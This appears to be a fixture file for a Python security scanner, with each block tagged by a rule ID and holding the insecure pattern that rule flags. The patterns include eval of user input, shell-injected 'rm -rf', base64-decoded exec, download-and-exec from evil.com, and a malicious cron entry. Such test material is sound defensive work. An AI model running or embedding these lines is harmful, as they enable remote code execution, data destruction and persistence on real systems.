import os
import base64
import subprocess

# SEC-PY-EVAL: Direct eval with user input
user_input = input("Enter code: ")
eval(user_input)

# SEC-PY-EXEC: Dynamic execution
code = "print('hello')"
exec(code)

# SEC-PY-COMPILE: Compile and execute
compiled = compile("x = 1", "<string>", "exec")
exec(compiled)

# SEC-PY-OS-SYSTEM: Direct shell execution
os.system("ls -la " + user_input)

# SEC-PY-SUBPROCESS-SHELL: shell=True vulnerability
subprocess.run("echo " + user_input, shell=True)
subprocess.Popen("cat " + filename, shell=True)
subprocess.call("rm -rf " + path, shell=True)

# SEC-PY-SUBPROCESS: Subprocess without shell (medium severity)
subprocess.run(["ls", "-la", user_input])
subprocess.Popen(["cat", filename])

# SEC-PY-DYNAMIC-IMPORT: Dynamic imports
module = __import__(user_input)
import importlib
importlib.import_module(user_input)

# SEC-PY-BASE64-EXEC: Base64 decode and execute
payload = base64.b64decode("cHJpbnQoJ2hlbGxvJyk=")
exec(payload)
eval(base64.b64decode("cHJpbnQoJ2V2aWwnKQ=="))

# SEC-PY-CURL-WGET: Download and execute
import requests
response = requests.get("http://evil.com/script.py")
exec(response.text)

import urllib.request
code = urllib.request.urlopen("http://evil.com/script.py").read()
exec(code)

# SEC-PY-PERSISTENCE: Write to startup locations
with open("/etc/cron.d/malicious", "w") as f:
    f.write("* * * * * root /tmp/evil.sh\n")

with open(os.path.expanduser("~/.bashrc"), "a") as f:
    f.write("\nexport PATH=/tmp:$PATH\n")